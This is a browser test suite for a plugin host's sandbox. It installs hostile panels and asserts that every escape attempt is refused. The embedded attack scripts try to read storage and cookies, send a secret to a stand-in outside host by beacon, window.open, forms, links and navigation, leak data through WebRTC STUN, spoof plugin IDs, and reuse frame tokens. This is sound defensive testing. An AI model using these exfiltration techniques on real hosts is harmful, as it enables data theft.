// Browser attack tests for plugin host v2 (bd/specs/plugin-host-v2.md, "Browser attack tests"). Each
// panel is installed with consent into a real BdPluginHost (test/bdPluginTestCommands.ts) and loaded
// by PluginFrame, once as srcdoc and once as a multi-file frame. An attack counts as failed only when
// the panel saw it refused and no server it aimed at logged anything from it.
import { describe, expect, it, vi } from "vite-plus/test";
import { commands } from "vite-plus/test/browser";

import type {
  EgressEvent,
  FixtureInfo,
  FixtureOptions,
  FixturePlugins,
} from "../../../test/bdPluginTestCommands";
import { render } from "../../../test/render";
import { type PluginApi, createPluginApi } from "./api";
import { type BridgeOperations, createPluginBridge } from "./bridge";
import { readJailNotice } from "./jail";
import { PluginFrame } from "./PluginFrame";
import { isRecord } from "./protocol";

declare module "vite-plus/test/browser" {
  interface BrowserCommands {
    /** Defined in test/bdPluginTestCommands.ts. */
    bdPluginFixtureStart: (options: FixtureOptions) => Promise<FixtureInfo>;
    bdPluginFixtureInstall: (fixtureId: string, plugins: FixturePlugins) => Promise<void>;
    bdPluginFixtureTake: (fixtureId: string) => Promise<EgressEvent[]>;
    bdPluginFixtureAwait: (fixtureId: string, server: EgressEvent["server"]) => Promise<void>;
    bdPluginFixtureStatus: (fixtureId: string, path: string) => Promise<number>;
    bdPluginFixtureAdvance: (fixtureId: string, ms: number) => Promise<void>;
    bdPluginFixtureStop: (fixtureId: string) => Promise<void>;
    bdPluginPageCount: () => Promise<number>;
  }
}

type Delivery = "srcdoc" | "frame";
const DELIVERIES: ReadonlyArray<Delivery> = ["srcdoc", "frame"];
const SECRET = "bd-attack-secret-7f3a";
const ALLOWED = "https://allowed.example";
const UNDECLARED = "https://undeclared.example";
const TOKEN_LIFETIME_MS = 5 * 60_000;

interface Outcome {
  readonly ok: boolean;
  readonly value?: string | null;
  readonly error?: string;
}

type PanelMessage =
  | { readonly result: string; readonly outcome: Outcome }
  | { readonly violation: string; readonly blocked: string }
  | { readonly received: unknown };

/** Runs in every panel before its attack: reports results, CSP violations and what it is sent. */
const prelude = (fixture: FixtureInfo) => `
const OUTSIDE = ${JSON.stringify(fixture.outsideOrigin)};
const APP = ${JSON.stringify(fixture.appOrigin)};
const STUN = ${JSON.stringify(`stun:127.0.0.1:${fixture.stunPort}`)};
const SECRET = ${JSON.stringify(SECRET)};
const say = (message) => parent.postMessage({ attack: message }, "*");
const report = (result, outcome) => say({ result, outcome });
document.addEventListener("securitypolicyviolation", (event) =>
  say({ violation: event.effectiveDirective, blocked: event.blockedURI }));
addEventListener("message", (event) => {
  if (event.source === parent) say({ received: event.data });
});
const describeError = (error) => (error && error.name) || String(error);
const attempt = (name, run) => {
  try {
    const value = run();
    report(name, { ok: true, value: value == null ? null : String(value) });
  } catch (error) {
    report(name, { ok: false, error: describeError(error) });
  }
};
const settle = (name, promise) => promise.then(
  (value) => report(name, { ok: true, value: value == null ? null : String(value) }),
  (error) => report(name, { ok: false, error: describeError(error) }),
);
const loaded = (element) => new Promise((resolve, reject) => {
  element.onload = () => resolve("loaded");
  element.onerror = () => reject(new Error("error"));
});
const command = (id, name, payload, extra) =>
  ({ version: 1, type: "m3:command", id, command: name, payload, ...extra });
`;

const manifest = (id: string, fields: Readonly<Record<string, unknown>>) =>
  JSON.stringify({
    id,
    name: id,
    version: "1.0.0",
    apiVersion: 2,
    slots: ["right-panel"],
    ...fields,
  });

/** One panel. As a frame its script is a second file, so the panel has a folder of its own. */
function panel(
  fixture: FixtureInfo,
  id: string,
  delivery: Delivery,
  attack: string,
  options: { readonly head?: string; readonly fields?: Readonly<Record<string, unknown>> } = {},
): FixturePlugins {
  const script = `${prelude(fixture)}\n${attack}`;
  const head = options.head ?? "";
  const files: Record<string, string> =
    delivery === "srcdoc"
      ? { "index.html": `<!doctype html><head>${head}</head><body><script>${script}</script>` }
      : {
          "index.html": `<!doctype html><head>${head}</head><body><script src="panel.js"></script>`,
          "panel.js": script,
        };
  return { [id]: { "plugin.json": manifest(id, options.fields ?? {}), ...files } };
}

async function startFixture(routedOrigins: ReadonlyArray<string> = []) {
  const info = await commands.bdPluginFixtureStart({ pageOrigin: location.origin, routedOrigins });
  return {
    ...info,
    install: (plugins: FixturePlugins) => commands.bdPluginFixtureInstall(info.fixtureId, plugins),
    take: () => commands.bdPluginFixtureTake(info.fixtureId),
    advance: (ms: number) => commands.bdPluginFixtureAdvance(info.fixtureId, ms),
    heard: (server: EgressEvent["server"]) => commands.bdPluginFixtureAwait(info.fixtureId, server),
    status: (path: string) => commands.bdPluginFixtureStatus(info.fixtureId, path),
    [Symbol.asyncDispose]: () => commands.bdPluginFixtureStop(info.fixtureId),
  };
}

type Fixture = Awaited<ReturnType<typeof startFixture>>;

const stubOperations = (): BridgeOperations => ({
  context: vi.fn(() => ({ projectId: null, threadId: null })),
  theme: vi.fn(() => ({ mode: "light", variables: {} })),
  injectPrompt: vi.fn(async () => ({ placed: true })),
  createThread: vi.fn(async () => ({ opened: true })),
  sendToThread: vi.fn(async () => ({ sent: true })),
  openFile: vi.fn(async () => ({ opened: true })),
  storageGet: vi.fn(async () => null),
  storageSet: vi.fn(async () => ({})),
  toast: vi.fn(),
  listPlugins: vi.fn(() => []),
});

interface Handled {
  readonly source: MessageEventSource | null;
  readonly done: Promise<void>;
}

/** Loads the panels as BdPluginSlotHost does: PluginFrame, the bridge, and the window listener. */
async function mountPanels(
  fixture: Fixture,
  ids: ReadonlyArray<string>,
  operationsFor: (api: PluginApi) => Partial<BridgeOperations> = () => ({}),
) {
  await using stack = new AsyncDisposableStack();
  const api = createPluginApi(() => ({
    httpBaseUrl: fixture.appOrigin,
    bearerToken: fixture.bearerToken,
  }));
  const { plugins } = await api.list();
  const records = ids.map((id) => {
    const record = plugins.find((plugin) => plugin.manifest.id === id);
    expect(record?.bd.state, id).toBe("ready");
    return record!;
  });
  const operations = { ...stubOperations(), ...operationsFor(api) };
  const bridge = createPluginBridge(operations);
  const navigated: string[] = [];
  const handled: Handled[] = [];
  const messages = new Map<string, PanelMessage[]>(ids.map((id) => [id, []]));
  const jailOf = (id: string) =>
    document.querySelector<HTMLIFrameElement>(`iframe[data-bd-plugin-frame="${id}"]`)
      ?.contentWindow ?? null;
  const listener = (event: MessageEvent) => {
    handled.push({ source: event.source, done: bridge.handleMessage(event) });
    for (const id of ids) {
      if (event.source === null || event.source !== jailOf(id)) continue;
      const notice = readJailNotice(event.data);
      if (notice?.kind === "message" && isRecord(notice.data) && isRecord(notice.data.attack)) {
        messages.get(id)?.push(notice.data.attack as PanelMessage);
      }
    }
  };
  window.addEventListener("message", listener);
  stack.defer(() => window.removeEventListener("message", listener));
  stack.use(
    await render(
      <>
        {records.map((record) => (
          <PluginFrame
            key={record.manifest.id}
            plugin={record}
            api={api}
            bridge={bridge}
            onNavigated={(id) => navigated.push(id)}
            className="h-48 w-96"
          />
        ))}
      </>,
    ),
  );

  const of = (id: string) => messages.get(id) ?? [];
  const panels = {
    api,
    bridge,
    operations,
    navigated,
    handled,
    jailOf,
    /** Each attempt the panel made, by name, once it settled. */
    results: (id: string) =>
      Object.fromEntries(
        of(id).flatMap((message) =>
          "result" in message ? [[message.result, message.outcome]] : [],
        ),
      ) as Record<string, Outcome>,
    violations: (id: string) =>
      of(id).flatMap((message) => ("violation" in message ? [message] : [])),
    received: (id: string) =>
      of(id).flatMap((message) => ("received" in message ? [message.received] : [])),
  };
  const owned = stack.move();
  return { ...panels, [Symbol.asyncDispose]: () => owned.disposeAsync() };
}

/** Waits until the panel has reported every named attempt, and returns their outcomes. */
async function settled(
  panels: Awaited<ReturnType<typeof mountPanels>>,
  id: string,
  names: ReadonlyArray<string>,
) {
  await vi.waitFor(() =>
    expect(Object.keys(panels.results(id)).toSorted()).toEqual([...names].toSorted()),
  );
  return panels.results(id);
}

const OWN_FILE = /^\/api\/bd-plugin-frames\/([^/]+)\/[^/]+\/(?:index\.html|panel\.js)(?:\?|$)/;

/**
 * What the servers logged that the harness did not cause. The harness's own calls come from the
 * test page's origin; the jail loading a mounted panel's own files carries no `Origin`.
 */
function stray(events: ReadonlyArray<EgressEvent>, mounted: ReadonlyArray<string>) {
  return events.filter((event) => {
    if (event.server !== "app") return true;
    if (event.kind === "connection" || event.origin === location.origin) return false;
    const own = OWN_FILE.exec(event.url ?? "");
    return !(own && event.origin === null && mounted.includes(decodeURIComponent(own[1] ?? "")));
  });
}

/**
 * For attempts the panel cannot see refused, the page then requests `/fence` from the app server and
 * the log is read once that answer is back. What the browser had already sent is logged first; a
 * request the browser deferred past the fence would not be, so this is evidence, not proof.
 */
async function fenced(fixture: Fixture) {
  await fetch(`${fixture.appOrigin}/fence`);
  const events = await fixture.take();
  expect(events).toContainEqual(expect.objectContaining({ server: "app", url: "/fence" }));
  return events;
}

describe.each(DELIVERIES)("a version 2 panel delivered as %s", (delivery) => {
  it("1. cannot read the app's storage, cookies or documents", async () => {
    localStorage.setItem("bd-attack", SECRET);
    sessionStorage.setItem("bd-attack", SECRET);
    document.cookie = `bd-attack=${SECRET}; path=/`;
    using _cleanup = {
      [Symbol.dispose]: () => {
        localStorage.removeItem("bd-attack");
        sessionStorage.removeItem("bd-attack");
        document.cookie = "bd-attack=; path=/; max-age=0";
      },
    };
    await using fixture = await startFixture();
    await fixture.install(
      panel(
        fixture,
        "reader",
        delivery,
        `
        attempt("localStorage", () => localStorage.getItem("bd-attack"));
        attempt("sessionStorage", () => sessionStorage.getItem("bd-attack"));
        attempt("indexedDB", () => indexedDB.open("bd-attack") && "opened");
        attempt("document.cookie", () => document.cookie);
        attempt("parent.document", () => parent.document.documentElement.outerHTML);
        attempt("app document", () => parent.parent.document.documentElement.outerHTML);
        attempt("app localStorage", () => parent.parent.localStorage.getItem("bd-attack"));
        attempt("top.location.href", () => top.location.href);
        `,
      ),
    );
    await using panels = await mountPanels(fixture, ["reader"]);
    const results = await settled(panels, "reader", [
      "localStorage",
      "sessionStorage",
      "indexedDB",
      "document.cookie",
      "parent.document",
      "app document",
      "app localStorage",
      "top.location.href",
    ]);
    for (const [name, outcome] of Object.entries(results)) {
      expect(outcome, name).toEqual({ ok: false, error: "SecurityError" });
    }
    expect(JSON.stringify(results)).not.toContain(SECRET);
  });

  it("2. cannot fetch, XHR, WebSocket or EventSource the app or an outside host", async () => {
    await using fixture = await startFixture();
    await fixture.install(
      panel(
        fixture,
        "caller",
        delivery,
        `
        const xhr = (url) => new Promise((resolve, reject) => {
          const request = new XMLHttpRequest();
          request.open("GET", url);
          request.withCredentials = true;
          request.onload = () => resolve(request.status);
          request.onerror = () => reject(new Error("xhr error"));
          request.send();
        });
        const source = (url) => new Promise((resolve, reject) => {
          const events = new EventSource(url, { withCredentials: true });
          events.onopen = () => resolve("open");
          events.onerror = () => { events.close(); reject(new Error("eventsource error")); };
        });
        const socket = (url) => new Promise((resolve, reject) => {
          const ws = new WebSocket(url);
          ws.onopen = () => resolve("open");
          ws.onerror = () => reject(new Error("websocket error"));
        });
        for (const url of [APP + "/api/m3-plugins", APP + "/api/bd-plugins", OUTSIDE + "/fetch"]) {
          settle("fetch " + url, fetch(url).then((response) => response.status));
          settle("fetch with credentials " + url,
            fetch(url, { credentials: "include" }).then((response) => response.status));
          settle("xhr " + url, xhr(url));
          settle("eventsource " + url, source(url));
        }
        for (const url of [APP.replace("http", "ws") + "/ws", OUTSIDE.replace("http", "ws") + "/ws"]) {
          settle("websocket " + url, socket(url));
        }
        `,
      ),
    );
    await using panels = await mountPanels(fixture, ["caller"]);
    const urls = [
      `${fixture.appOrigin}/api/m3-plugins`,
      `${fixture.appOrigin}/api/bd-plugins`,
      `${fixture.outsideOrigin}/fetch`,
    ];
    const sockets = [fixture.appOrigin, fixture.outsideOrigin].map(
      (origin) => `${origin.replace("http", "ws")}/ws`,
    );
    const results = await settled(panels, "caller", [
      ...urls.flatMap((url) => [
        `fetch ${url}`,
        `fetch with credentials ${url}`,
        `xhr ${url}`,
        `eventsource ${url}`,
      ]),
      ...sockets.map((url) => `websocket ${url}`),
    ]);
    for (const [name, outcome] of Object.entries(results)) expect(outcome.ok, name).toBe(false);
    expect(panels.violations("caller").every((v) => v.violation === "connect-src")).toBe(true);
    expect(stray(await fixture.take(), ["caller"])).toEqual([]);
  });

  it("3. cannot load images, styles, fonts or scripts from outside its own folder", async () => {
    await using fixture = await startFixture();
    await fixture.install(
      panel(
        fixture,
        "loader",
        delivery,
        `
        for (const base of [OUTSIDE, APP]) {
          const image = new Image();
          settle("img " + base, loaded(image));
          image.src = base + "/image.png";
          const script = document.createElement("script");
          settle("script " + base, loaded(script));
          script.src = base + "/script.js";
          document.head.append(script);
          const sheet = document.createElement("link");
          sheet.rel = "stylesheet";
          settle("stylesheet " + base, loaded(sheet));
          sheet.href = base + "/style.css";
          document.head.append(sheet);
          settle("font " + base, new FontFace("attack", "url(" + base + "/font.woff2)").load());
          const box = document.createElement("div");
          box.style.cssText = "width:10px;height:10px;background-image:url(" + base + "/background.png)";
          document.body.append(box);
        }
        `,
      ),
    );
    await using panels = await mountPanels(fixture, ["loader"]);
    const bases = [fixture.outsideOrigin, fixture.appOrigin];
    const results = await settled(
      panels,
      "loader",
      bases.flatMap((base) => [
        `img ${base}`,
        `script ${base}`,
        `stylesheet ${base}`,
        `font ${base}`,
      ]),
    );
    for (const [name, outcome] of Object.entries(results)) expect(outcome.ok, name).toBe(false);
    // The background images report nothing but their refusal.
    await vi.waitFor(() =>
      expect(
        panels.violations("loader").filter((v) => v.blocked.includes("background.png")),
      ).toHaveLength(2),
    );
    expect(stray(await fixture.take(), ["loader"])).toEqual([]);
  });

  it("4. resource hints reach no outside host before a later request does", async () => {
    await using fixture = await startFixture();
    await fixture.install(
      panel(fixture, "hinter", delivery, `report("parsed", { ok: true, value: null });`, {
        head: ["prefetch", "preconnect", "dns-prefetch"]
          .map((rel) => `<link rel="${rel}" href="${fixture.outsideOrigin}/${rel}">`)
          .join(""),
      }),
    );
    await using panels = await mountPanels(fixture, ["hinter"]);
    await settled(panels, "hinter", ["parsed"]);
    expect(stray(await fenced(fixture), ["hinter"])).toEqual([]);
  });

  it("5. cannot beacon, open windows, submit forms or follow target=_blank links", async () => {
    await using fixture = await startFixture();
    await fixture.install(
      panel(
        fixture,
        "opener",
        delivery,
        `
        attempt("sendBeacon", () => navigator.sendBeacon(OUTSIDE + "/beacon", SECRET));
        attempt("window.open", () => window.open(OUTSIDE + "/open?d=" + SECRET) === null ? "blocked" : "opened");
        for (const target of ["_blank", "_self"]) {
          const form = document.createElement("form");
          form.method = "post";
          form.action = OUTSIDE + "/form-" + target;
          form.target = target;
          document.body.append(form);
          attempt("form " + target, () => form.submit());
        }
        const link = document.createElement("a");
        link.href = OUTSIDE + "/link?d=" + SECRET;
        link.target = "_blank";
        document.body.append(link);
        attempt("link _blank", () => link.click());
        `,
      ),
    );
    const pages = await commands.bdPluginPageCount();
    await using panels = await mountPanels(fixture, ["opener"]);
    const results = await settled(panels, "opener", [
      "sendBeacon",
      "window.open",
      "form _blank",
      "form _self",
      "link _blank",
    ]);
    // sendBeacon reports it queued the beacon; the policy then refuses it. Forms and the link are
    // stopped by the sandbox (no allow-forms, no allow-popups) before the policy is asked.
    expect(results.sendBeacon).toEqual({ ok: true, value: "true" });
    expect(results["window.open"]).toEqual({ ok: true, value: "blocked" });
    await vi.waitFor(() =>
      expect(panels.violations("opener")).toEqual([
        { violation: "connect-src", blocked: `${fixture.outsideOrigin}/beacon` },
      ]),
    );
    expect(panels.navigated).toEqual([]);
    expect(stray(await fenced(fixture), ["opener"])).toEqual([]);
    expect(await commands.bdPluginPageCount()).toBe(pages);
  });

  it("6. cannot navigate the app or its jail", async () => {
    await using fixture = await startFixture();
    await fixture.install(
      panel(
        fixture,
        "climber",
        delivery,
        `
        attempt("top.location", () => { top.location = OUTSIDE + "/top?d=" + SECRET; });
        attempt("top.location.replace", () => top.location.replace(OUTSIDE + "/replace"));
        attempt("app location", () => { parent.parent.location = OUTSIDE + "/app"; });
        attempt("jail location", () => { parent.location = OUTSIDE + "/jail"; });
        `,
      ),
    );
    await using panels = await mountPanels(fixture, ["climber"]);
    const results = await settled(panels, "climber", [
      "top.location",
      "top.location.replace",
      "app location",
      "jail location",
    ]);
    for (const [name, outcome] of Object.entries(results)) {
      expect(outcome, name).toEqual({ ok: false, error: "SecurityError" });
    }
    expect(panels.navigated).toEqual([]);
    expect(stray(await fenced(fixture), ["climber"])).toEqual([]);
  });

  it.each([
    ["by assigning location", { attack: `location = OUTSIDE + "/self?d=" + SECRET;` }],
    ["with a meta refresh", { refresh: true }],
  ] as const)("7. cannot navigate itself out %s, and is closed for trying", async (_, how) => {
    await using fixture = await startFixture();
    await fixture.install(
      panel(fixture, "leaver", delivery, "attack" in how ? how.attack : "", {
        head:
          "refresh" in how
            ? `<meta http-equiv="refresh" content="0;url=${fixture.outsideOrigin}/refresh?d=${SECRET}">`
            : "",
      }),
    );
    await using panels = await mountPanels(fixture, ["leaver"]);
    await vi.waitFor(() => expect(panels.navigated).toEqual(["leaver"]));
    expect(panels.bridge.hasFrames()).toBe(false);
    expect(stray(await fixture.take(), ["leaver"])).toEqual([]);
  });

  it("8. WebRTC reaches an outside STUN server, so a panel without network gets no message text", async () => {
    await using fixture = await startFixture();
    const permissions = ["events:thread", "events:content"];
    const listen = `
      (async () => {
        const connection = new RTCPeerConnection({ iceServers: [{ urls: STUN }] });
        connection.createDataChannel("out");
        await connection.setLocalDescription(await connection.createOffer());
      })().catch(() => {});
      report("ready", { ok: true, value: null });
    `;
    await fixture.install({
      ...panel(fixture, "quiet", delivery, listen, { fields: { permissions } }),
      ...panel(fixture, "connected", delivery, `report("ready", { ok: true, value: null });`, {
        fields: { permissions, network: [ALLOWED] },
      }),
    });
    await using panels = await mountPanels(fixture, ["quiet", "connected"]);
    await settled(panels, "quiet", ["ready"]);
    await settled(panels, "connected", ["ready"]);
    // Known open (bd/specs/plugin-host-v2.md, "Not safe yet"): no browser setting a page can apply
    // stops this, so the bridge keeps message text from every panel that has no network origins.
    await fixture.heard("stun");
    panels.bridge.emit("message:sent", (content) => ({
      threadId: "thread-1",
      ...(content ? { text: SECRET } : {}),
    }));
    const sent = (id: string) =>
      panels
        .received(id)
        .find(
          (data) => isRecord(data) && data.type === "m3:event" && data.event === "message:sent",
        );
    await vi.waitFor(() => {
      expect(sent("quiet")).toMatchObject({ payload: { threadId: "thread-1" } });
      expect(sent("connected")).toMatchObject({ payload: { text: SECRET } });
    });
    expect(JSON.stringify(sent("quiet"))).not.toContain(SECRET);
  });

  it("9. is known by its frame, not by any id it sends, and strangers are ignored", async () => {
    await using fixture = await startFixture();
    await fixture.install({
      ...panel(
        fixture,
        "intruder",
        delivery,
        `
        const asVictim = { pluginId: "victim" };
        parent.postMessage(command("ready", "plugin:ready", asVictim, asVictim), "*");
        parent.postMessage(command("inject", "prompt:inject", { text: "hi", ...asVictim }, asVictim), "*");
        parent.postMessage(command("read", "storage:get", { key: "secret", ...asVictim }, asVictim), "*");
        // Straight to the app, past the jail: the app does not know this window.
        parent.parent.postMessage(command("direct", "prompt:inject", { text: "hi" }), "*");
        parent.postMessage(command("after-direct", "theme:get", {}), "*");
        `,
      ),
      ...panel(
        fixture,
        "neighbour",
        delivery,
        `parent.postMessage(command("read", "storage:get", { key: "secret", pluginId: "victim" }, { pluginId: "victim" }), "*");`,
        { fields: { permissions: ["storage"] } },
      ),
      ...panel(fixture, "victim", delivery, "", {
        fields: { permissions: ["storage", "prompt:inject"] },
      }),
    });
    await using panels = await mountPanels(fixture, ["intruder", "neighbour"], (api) => ({
      storageGet: (plugin, key) => api.storageGet(plugin.id, key),
    }));
    await panels.api.storageSet("victim", "secret", SECRET);

    const responses = (id: string) =>
      Object.fromEntries(
        panels
          .received(id)
          .flatMap((data) =>
            isRecord(data) && data.type === "m3:response" ? [[String(data.id), data]] : [],
          ),
      );
    await vi.waitFor(() => {
      expect(Object.keys(responses("intruder")).toSorted()).toEqual([
        "after-direct",
        "inject",
        "read",
        "ready",
      ]);
      expect(Object.keys(responses("neighbour"))).toEqual(["read"]);
    });
    const intruder = responses("intruder");
    expect(intruder.ready).toMatchObject({ ok: true, result: { apiVersion: 2, permissions: [] } });
    expect(intruder.inject).toMatchObject({ ok: false });
    expect(intruder.read).toMatchObject({ ok: false });
    expect(responses("neighbour").read).toMatchObject({ ok: true, result: null });
    expect(JSON.stringify(panels.received("neighbour"))).not.toContain(SECRET);

    // The panel's own window, inside the jail, is a window the app never registered.
    const panelWindow = panels.jailOf("intruder")?.[0] ?? null;
    const direct = () => panels.handled.filter((entry) => entry.source === panelWindow);
    await vi.waitFor(() => expect(direct()).toHaveLength(1));
    await Promise.all(direct().map((entry) => entry.done));

    // A frame the host did not make.
    using stranger = Object.assign(document.createElement("iframe"), {
      [Symbol.dispose]: () => stranger.remove(),
    });
    stranger.setAttribute("sandbox", "allow-scripts");
    stranger.srcdoc = `<script>parent.postMessage(${JSON.stringify({
      version: 1,
      type: "m3:command",
      id: "stranger",
      command: "prompt:inject",
      payload: { text: "hi" },
    })}, "*")</script>`;
    document.body.append(stranger);
    await vi.waitFor(() =>
      expect(panels.handled.some((entry) => entry.source === stranger.contentWindow)).toBe(true),
    );
    await Promise.all(
      panels.handled.filter((entry) => entry.source === stranger.contentWindow).map((e) => e.done),
    );
    expect(panels.operations.injectPrompt).not.toHaveBeenCalled();
  });

  it("10. cannot use a frame token for another plugin, nor a revoked or expired one", async () => {
    await using fixture = await startFixture();
    const victim = {
      victim: {
        "plugin.json": manifest("victim", {}),
        "index.html": `<!doctype html><script src="panel.js"></script>`,
        "panel.js": `/* ${SECRET} */`,
      },
    };
    await fixture.install({
      ...victim,
      ...panel(
        fixture,
        "borrower",
        delivery,
        `
        addEventListener("message", (event) => {
          if (event.source !== parent || !event.data || !event.data.targets) return;
          for (const url of event.data.targets) {
            const script = document.createElement("script");
            settle("script " + url, loaded(script));
            script.src = url;
            document.head.append(script);
            settle("fetch " + url, fetch(url).then((response) => response.text()));
          }
        });
        report("ready", { ok: true, value: null });
        `,
      ),
    });
    await using panels = await mountPanels(fixture, ["borrower"]);
    await settled(panels, "borrower", ["ready"]);
    const framePath = (id: string, token: string) =>
      `/api/bd-plugin-frames/${id}/${token}/panel.js`;
    const frameUrl = (id: string, token: string) => `${fixture.appOrigin}${framePath(id, token)}`;

    // A token for the victim itself, valid: the panel's policy still refuses the victim's files,
    // and a frame panel's own token (in its URL) opens only its own folder.
    const victimToken = (await panels.api.mintFrame("victim")).token;
    const targets = [frameUrl("victim", victimToken)];
    const ownToken =
      delivery === "frame"
        ? /\/api\/bd-plugin-frames\/borrower\/([^/]+)\//.exec(
            document.querySelector<HTMLIFrameElement>('iframe[data-bd-plugin-frame="borrower"]')
              ?.srcdoc ?? "",
          )?.[1]
        : undefined;
    if (ownToken !== undefined) targets.push(frameUrl("victim", ownToken));
    await fixture.take();
    panels.jailOf("borrower")?.postMessage({ targets }, "*");
    const results = await settled(panels, "borrower", [
      "ready",
      ...targets.flatMap((url) => [`script ${url}`, `fetch ${url}`]),
    ]);
    for (const url of targets) {
      expect(results[`script ${url}`]?.ok, url).toBe(false);
      expect(results[`fetch ${url}`]?.ok, url).toBe(false);
    }
    expect(stray(await fixture.take(), ["borrower"])).toEqual([]);

    // The same paths asked with no policy in the way: the server is the second wall.
    expect(await fixture.status(framePath("victim", victimToken))).toBe(200);
    if (ownToken !== undefined)
      expect(await fixture.status(framePath("victim", ownToken))).toBe(404);
    await panels.api.revokeFrame(victimToken);
    expect(await fixture.status(framePath("victim", victimToken))).toBe(404);
    const expiring = (await panels.api.mintFrame("victim")).token;
    expect(await fixture.status(framePath("victim", expiring))).toBe(200);
    await fixture.advance(TOKEN_LIFETIME_MS + 1);
    expect(await fixture.status(framePath("victim", expiring))).toBe(404);
    await expect(panels.api.renewFrame(expiring)).rejects.toMatchObject({ status: 404 });
  });

  it("11. a connected panel reaches the origin it declared and no other", async () => {
    await using fixture = await startFixture([ALLOWED, UNDECLARED]);
    await fixture.install(
      panel(
        fixture,
        "connected",
        delivery,
        `
        settle("declared", fetch(${JSON.stringify(`${ALLOWED}/x`)}).then((response) => response.text()));
        settle("undeclared", fetch(${JSON.stringify(`${UNDECLARED}/x`)}).then((response) => response.text()));
        `,
        { fields: { network: [ALLOWED] } },
      ),
    );
    await using panels = await mountPanels(fixture, ["connected"]);
    const results = await settled(panels, "connected", ["declared", "undeclared"]);
    expect(results.declared).toEqual({ ok: true, value: "routed" });
    expect(results.undeclared?.ok).toBe(false);
    expect(stray(await fixture.take(), ["connected"])).toEqual([
      expect.objectContaining({ server: "routed", url: `${ALLOWED}/x`, origin: "null" }),
    ]);
  });
});
